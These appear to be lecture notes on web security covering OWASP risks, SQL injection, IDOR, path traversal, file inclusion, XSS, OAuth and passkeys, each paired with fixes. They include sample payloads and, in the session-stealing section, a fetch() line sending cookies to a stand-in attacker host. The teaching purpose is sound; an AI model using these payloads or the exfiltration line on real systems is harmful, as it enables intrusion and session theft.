## Attack Surface
 
### The Golden Rule of Web Security
 
**Never Trust the Client**
 
- **The Client is Compromised**: The browser is entirely under the user's control.
- **Manipulation**: Users can modify HTML, bypass JS validation, change HTTP headers, and edit cookies.
- **Implication**: Client-side validation (e.g., JS regex for passwords) is for **User Experience (UX), not Security**.
- **Rule**: All security validation must happen on the **Server**.
 
#### Why do we never trust the client?
 
- The client is outside of your control, runs on the user's machine; if the machine is compromised, the browser is compromised.
- The machine is not who you think it is.
 
### Attack Surface Overview
 
The attack surface consists of three main areas:
 
#### The Server
 
What the application reads and runs:
- Forms, uploads, URL parameters, headers, cookies
- API endpoints nobody links to
- Objects nobody checks (BOLA)
- Fields nobody meant you to set (mass assignment)
- The entire supply chain (all software running on the server)
 
**Potential vulnerabilities:**
- Exposed objects in a REST API
- Fields in the input that are not meant to be set by the user
- Supply chain: all software running on the server could have vulnerabilities
 
#### The Client
 
What runs in the browser:
- `innerHTML = location.hash` is DOM XSS in one line
- Tokens stored in localStorage
- Hacked chat widgets reading payment forms (Magecart)
- API keys written into JavaScript
 
**Potential vulnerabilities:**
- Arbitrary code execution from the user's side
- **Tokens**: Could be stored in localStorage
- Can contain cookies and access tokens
- Attackers could send themselves session keys to take over user sessions
- Requires users to be poisoned or affected by malicious code
- **Hacked widgets**: Purpose is to read the payment form
- Common attack surface; attacker needs to expose an import to access credit card fields
- Developer responsibility: not the fault of third-party tools
- **location.hash**: Gives a hash symbol `#` reference to the server in JavaScript
- Stuff on the client side might be sent to the server this way
- Can be achieved with code injection using malicious HTML
 
#### The Person
 
Who is asked to decide:
- Phishing and social engineering
- Help desk and password reset flow
- Consent screens
 
**Examples:**
- Password reset procedures: Can this be abused by the attacker? Yes—attackers can use social engineering ("I want to access my deceased relative's account to look at photos").
 
---
 
## OWASP
 
### About OWASP
 
- **Open Web Application Security Project ([OWASP](https://owasp.org/))**: A non-profit foundation that works to improve software security.
- **The OWASP Top 10**: A standard awareness document representing the most critical security risks to web applications.
- **Community content**: [https://owasp.org/www-community/](https://owasp.org/www-community/)
 
### OWASP 2025 vs. 2021
 
Main problems remain largely the same:
- Broken Access Control
- Security Misconfiguration
- Software Supply Chain Failures
- And others...
 
---
 
## Key Vulnerabilities
 
### Injection (SQL Injection / SQLi)
 
**Scenario**: Untrusted data arrives as part of a command.
 
**The vulnerable code**:
```sql
query = "SELECT * FROM users " +
"WHERE name = '" + userIn + "'";
```
 
**What is wrong with this?**
- This gets all names from the users table where the name equals the user input.
- However, `userIn` is just a string—it could be anything, including a single quote.
 
**The attack**: `' OR '1'='1` closes the string and exploits the query:
```sql
SELECT * FROM users WHERE name = '' OR '1'='1'
```
 
Since `1=1` is always true, this returns **every record** from the table.
 
**Another example using UNION**:
```sql
SELECT name, grade FROM grades WHERE student = 10050
UNION SELECT username, password FROM users
```
 
- UNION appends the results from both queries.
- The first SELECT gets name and grade.
- The second SELECT gets username and password from all users.
- This works if the number of columns are the same between both tables.
- Technically, you could retrieve everything from every table.
 
**How to prevent this:**
- Don't concatenate user input; treat it as a pure string, not as a command.
- Treat input as data, not as code.
 
### Fixing SQL Injection
 
**The Solution**: Use parameterized queries.
 
- Never concatenate input into the SQL string.
- Let the database driver bind it using placeholders, not quotes.
- The value arrives as data, never as code.
 
### Insecure Direct Object References (IDOR)
 
Direct access to an object by user-supplied input, with **no authorization check**.
 
**The attack**:
```
GET /student/grades?id=10050  (yours)
GET /student/grades?id=10051  (another student's grades)
```
 
Changing the ID parameter returns another student's grades.
 
**The fix**:
- Check ownership on the server, every time:
```javascript
if (current_user.id != grade.student_id) return 403;
```
- UUIDs raise the cost of enumeration; they do not replace the authorization check.
 
### Filenames From the User
 
The client picks a filename; the server resolves it. This creates two vulnerabilities:
 
#### Path Traversal
 
The filename climbs out of the directory:
```
GET /files?file=../../../../etc/passwd
```
 
This can be used to get arbitrary files on the server. You need to ensure that the client doesn't have permission to access directories they shouldn't.
 
#### Local File Inclusion (LFI)
 
The filename picks the code:
```php
include($_GET['page']);
// ?page=about.php , or ?page=../uploads/shell.php
```
 
In PHP, this includes and executes whatever page the user supplies:
- Intentionally, you want them to see the about page, etc.
- Problematically, `$_GET[]` reads and executes files.
- The dangerous part is directing to an uploaded file that executes code.
 
**Fix for both vulnerabilities**:
- Never take a path directly from the request.
- Resolve it and check that it's still inside the root directory.
- Alternatively, use a fixed map of names to files.
 
### Cross-Site Scripting (XSS)
 
**Concept**: The attacker attacks other users, not the database.
 
**The Mechanism**:
1. Attacker posts a comment: `<script>sendCookiesToAttacker()</script>`
2. Server saves the comment.
3. When you view the page, your browser executes the script.
4. Attacker can then access your cookies and sessions.
 
If you get users to execute code on the page, the attacker can access their cookies and sessions and act as them. For this to work, the attacker needs to inject malicious code where other users can see it, like in a chat application (Discord)—this is called **Cross-Site Scripting (XSS)**.
 
### XSS Variants
 
#### Reflected XSS
 
- Input is immediately returned in the error message or search result.
- Attack: `site.com/search?q=<script>...` (sent via email).
- Here, the attacker injects a script into the query and has the server reflect it back.
 
#### Attribute Injection
 
Breaking out of HTML attributes to add event handlers:
```html
<!-- Code: -->
<img src="user.jpg" alt="USER_INPUT">
 
<!-- Attack input: -->
" onload="alert(1)
 
<!-- Result: -->
<img src="user.jpg" alt="" onload="alert(1)">
```
 
Here, the user-supplied input escapes the quote and creates executable JavaScript.
 
### The Kill Chain: Stealing Sessions
 
How does an alert box lead to account takeover?
 
**Goal**: Steal the session ID (cookie) or JWT and become the user.
 
A JWT is `header.payload.signature` (base64url encoded, not encrypted)—anyone can read it, and a guessable secret can forge it.
 
**Step 1 – Access**: The script reads the sensitive data.
```javascript
var secret = document.cookie; // Or localStorage
```
 
**Step 2 – Exfiltration**: The script sends the data to the attacker.
```javascript
fetch('http://attacker-domain.com/collect?cookie=' + secret);
```
 
The stolen cookie is sent to the attacker's URL.
 
**Step 3 – Result**: Attacker checks their server logs, copies the session ID, and logs in as the victim.
 
### XSS Defenses
 
#### Context-Aware Encoding (The Primary Defense)
 
- Encode special characters before rendering: `<` becomes `&lt;`, so it is text, not code.
- Most modern frameworks do this automatically.
 
#### HttpOnly Cookies (Defense in Depth)
 
- Flag session cookies with `HttpOnly`: JavaScript cannot read `document.cookie`.
- If XSS still succeeds, the attacker does not get the session ID.
- Note: The attacker may still act as the user through other means.
 
#### Content Security Policy (CSP)
 
- An HTTP header naming which scripts may run: `Content-Security-Policy: default-src 'self'`.
- By setting the content-security policy, you ensure that only code from the page itself runs, reducing places where attackers can inject code.
- Do not try to enforce the defense yourself—most frameworks do this already, and you will get it wrong.
 
### Broken Authentication
 
Usually a logic or configuration error, not a code bug.
 
**Common Mistakes**:
- Weak password policies (e.g., allowing "123456").
- No lockout mechanism (allowing brute force attacks).
- Session IDs in the URL (visible in history/logs).
 
*Note: What turns a leaked hash table into passwords—salt, work factor, wordlists—is covered in Lecture 5.*
 
**The Fix**:
- Implement Multi-Factor Authentication (MFA) to defeat weak passwords.
- Use standard libraries for session management and authentication.
- Don't roll your own crypto!
- Use well-established crypto libraries; attackers have already tried to attack these for thousands of hours. If they haven't succeeded, you're probably safe.
 
---
 
## Authentication Beyond Passwords
 
### Delegated Identity: OAuth 2.0 and OIDC
 
**The problem**: Every site that keeps its own password store is another place to lose one, and users reuse passwords anyway.
 
**The solution**: The application never sees the password. An identity provider authenticates the user; the application receives a **token** instead.
- The token acts as proof: "Yes, I am user X, and you can act as me."
 
**OAuth 2.0** delegates authorization:
- An access token, limited by scopes, lets a client call an API on your behalf.
- Limits the scope to what the bearer of the token can do.
- The client can then call an API on the user's behalf.
 
**OIDC (OpenID Connect)** adds the identity layer:
- Provides a signed ID token that says who authenticated.
- Gives proof of which user authenticated.
 
**SSO (Single Sign-On)**:
- One identity provider, many applications that trust it.
 
### The Authorization Code Flow
 
**Key participants**:
 
- **Resource Owner**: The person who owns the resource, like a file on Google Drive.
- **Application**: Makes an authorization request to an OAuth service on behalf of the user.
- In the request, there's a state parameter to prevent replay attacks.
- **OAuth Service**: Authenticates the user and manages the authorization flow.
 
**The flow**:
1. The resource owner supplies their credentials to the auth service.
2. The auth service asks for user consent: "Does the user allow this application to access these resources?"
3. After consent is granted, the auth service sends a short-lived code via browser.
4. The application uses the code to talk directly to the auth service to request an access token.
5. The OAuth service sends the token back.
6. The application makes an API request with the token in the header (typically as `Authorization: Bearer <token>`).
7. The token proves to the resource that the application is authorized to access it.
8. The resource checks the token with the authorization service. If valid, the resource is sent back.
 
### Federated Identity: Pros and Cons
 
**Advantages**:
- Fewer passwords to remember.
- One place to revoke access.
- **Passkeys**: Public-key credentials bound to the site's origin—nothing to phish.
 
**Disadvantages**:
- The application trusts a third party and must check the **redirect URI** properly.
- Not checking the redirect properly can lead to attackers stealing the token/code (a classic OAuth bug).
- **Consent phishing**: A real login page asking to grant a real scope to the wrong application.
- Users just press consent but need to carefully verify that the resource asking for consent is correct, not a malicious fake.
 
**For individuals**:
- A password manager beats memory; a passkey beats both.
- Easy to revoke access to resources: just tell your identity provider (e.g., Google) you no longer want to grant access to specific resources.
 
### OAuth: The Principles It Skipped
 
Each principle below was skipped at design time; each fix was bolted on afterwards.
 
- **Least Privilege**: A bearer token is authority.
- Fix: Sender-constrained tokens.
- **Complete Mediation**: `redirect_uri` is believed as sent.
- Fix: Exact match, state, PKCE (Public Key Cryptography Extension).
- **Fail-Safe Defaults**: PKCE was optional, and secrets went to clients that cannot keep them.
- Fix: Both are now mandatory.
- **Economy of Mechanism**: Four grants, and each pair of flows brought an attack.
- Fix: The extras go.
 
**Further reading**:
- §7.9 [Consent phishing](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1#section-7.9)
- §7.13 [Redirection](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1#section-7.13)
- §7.15 [Mix-up](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1#section-7.15)
 
### Passkeys (WebAuthn): No Shared Secret
 
**How it works**:
- **A key pair per account**: The private key is stored safely (enclave, TPM, or password manager); the server keeps only the public key.
- **Enroll and sign in are one ceremony**: The site sends a challenge and its origin; the device makes a key or signs the challenge with the existing key.
- **Nothing is shared**: A stolen user database holds only public keys—the key signs for the real origin only.
 
**Advantages over passwords**:
- Nothing to reuse, guess, or phish.
 
**Disadvantages**:
- Stolen device (holds the private key).
- Account recovery is problematic—if your device is stolen, you can't log in if the resource only supports passkeys.
 
**Combination with OAuth**:
- OAuth delegates access; a passkey proves identity.
 
---
 
## Defensive Architecture
 
### How to Build Secure Apps
 
#### Defense in Depth
 
Layered security—if one layer fails, the next holds:
- If the firewall fails, authentication holds.
- If authentication fails, input validation holds.
 
#### Least Privilege
 
- The web server should not run as root.
- The database user should not have `DROP TABLE` rights.
- Services should only have the access rights they **need**, nothing more.
 
**Example**: The database should not be allowed to drop the entire database.
 
#### Reduce the Attack Surface
 
- Fewer dependencies.
- Less user input.
- Regularly review if you actually **need** external dependencies.
 
#### No Security by Obscurity
 
- A hidden URL is not a control.
- `robots.txt`, `/.git`, and `/backup` are found by anyone who looks.
- Hiding things, making them long and hard to guess is not security.
- It makes things harder for the attacker, but not impossible.
 
**Note**: `robots.txt` is a file that web scrapers read on your server and tells them which folders NOT to index.
 
#### Logging and Alerting
 
- Implement comprehensive logging.
- Set up alerts for suspicious activity.
 
#### Testing
 
- Regularly test your security controls.
- Take guidance from the OWASP Top 10 to identify common mistakes.
 
---
 
## The Security Toolbox
 
### The Hacker's Toolbox: Warning
 
```
⚠️  WARNING
 
Some of these tools are powerful. Using them on networks or websites you do not own
(or do not have explicit written permission to test) can be illegal.
 
Only use these on:
• Your own projects.
• Official practice environments (e.g., OWASP Juice Shop, HackTheBox).
```
 
### Browser Tools
 
What the browser tells you before you send anything yourself.
 
#### Browser Developer Tools (F12)
 
- **Network Tab**: See API requests, headers, and parameters hidden from the UI.
- **Storage Tab**: Check for sensitive data in LocalStorage or Cookies.
 
### Crafting Requests by Hand
 
Modify the browser's own request by changing:
- What it asks for
- Who it claims to be
 
**Start from a real request**: F12 → Network → right-click → Copy as cURL
 
Then change one thing and send it:
```bash
curl -i 'http://127.0.0.1:8080/grades?id=10051' \
-H 'Cookie: session=eyJhbGciOi...'
```
 
**Flags**:
- `-i`: Prints status and headers. A `200` response carrying somebody else's data is the whole exploitation.
- A session cookie is a bearer credential (like an OAuth token)—which is why `HttpOnly` matters and why stealing one requires no password.
 
### Automated Scanners: What They Find, What They Miss
 
#### Tools:
 
- **nmap --script vuln**: A network scanner's vulnerability scripts. Finds known services and known CVEs.
- **Gobuster / Dirb**: Guess paths from a wordlist: `/admin`, `/backup`, `/.git`. Or fetch `robots.txt`, which lists paths the owner didn't want crawled.
- **Nikto**: Server versions, default files, header trivia.
- **SQLMap**: Automates injection once somebody has found it.
 
#### Limitations:
 
They find what is **known and reachable**. They do not find:
- That an ID has no ownership check (IDOR)
- That a signing secret is guessable
- Logic flaws in authorization
 
### Interception Proxies
 
#### Burp Suite (Community Edition)
 
- Acts as a "Man-in-the-Middle" between your browser and the server.
- **Repeater**: Capture a request, change one parameter, send it, read the reply. Rinse and repeat.
 
#### OWASP ZAP (Zed Attack Proxy)
 
- The open-source alternative to Burp.
- Offers automated scanning.